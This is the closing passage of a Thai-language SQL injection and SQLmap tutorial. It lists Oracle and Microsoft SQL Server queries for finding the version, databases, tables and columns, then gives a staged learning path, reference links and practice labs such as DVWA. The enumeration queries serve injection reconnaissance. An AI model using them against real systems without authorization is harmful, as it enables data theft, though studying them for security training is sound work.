SELECT column_name FROM user_tab_columns WHERE table_name='TABLE_NAME'
```

#### Microsoft SQL Server:
```sql
-- Version detection
SELECT @@version

-- Database names
SELECT name FROM sys.databases

-- Table names
SELECT name FROM sys.tables

-- Column names
SELECT column_name FROM information_schema.columns WHERE table_name='table_name'
```

---

## 🎯 สรุปและเส้นทางการเรียนรู้

### การเรียนรู้แบบขั้นตอน:

#### ระดับ Beginner (1-2 สัปดาห์):
1. ทำความเข้าใจพื้นฐาน SQL injection
2. ติดตั้งและทดลองใช้ SQLmap basic
3. ทดสอบกับ vulnerable applications
4. เรียนรู้การอ่าน output และ error messages

#### ระดับ Intermediate (1 เดือน):
1. เรียนรู้เทคนิคต่างๆ (BEUSTQ)
2. การใช้ level และ risk settings
3. การ enumerate ฐานข้อมูล
4. การใช้ tamper scripts พื้นฐาน

#### ระดับ Advanced (2-3 เดือน):
1. การเขียน custom tamper scripts
2. การใช้ SQLmap API
3. การผสมผสานกับเครื่องมืออื่น
4. การทดสอบ complex applications

#### ระดับ Expert (6+ เดือน):
1. การ research ช่องโหว่ใหม่
2. การพัฒนา custom tools
3. การสอนและถ่ายทอดความรู้
4. การมีส่วนร่วมใน SQLmap development

### แหล่งความรู้เพิ่มเติม:

#### Documentation:
- [SQLmap User's Manual](https://github.com/sqlmapproject/sqlmap/wiki/Usage)
- [OWASP SQL Injection Prevention](https://owasp.org/www-community/attacks/SQL_Injection)
- [PortSwigger Web Security Academy](https://portswigger.net/web-security/sql-injection)

#### Practice Platforms:
- **DVWA** - Damn Vulnerable Web Application
- **WebGoat** - OWASP WebGoat
- **SQLi Labs** - Pentester Lab
- **VulnHub VMs** - Vulnerable virtual machines

#### Community:
- SQLmap GitHub Issues และ Discussions
- OWASP Local Chapters
- DEF CON และ Security Conferences
- Bug Bounty Communities

---

*📝 บทเรียนนี้จัดทำขึ้นเพื่อการศึกษาและการทดสอบความปลอดภัยอย่างถูกกฎหมายเท่านั้น*

**เวอร์ชัน:** 1.0  
**วันที่อัพเดท:** ${new Date().toLocaleDateString('th-TH')}  
**ผู้เขียน:** Web Security Testing Tool Project Team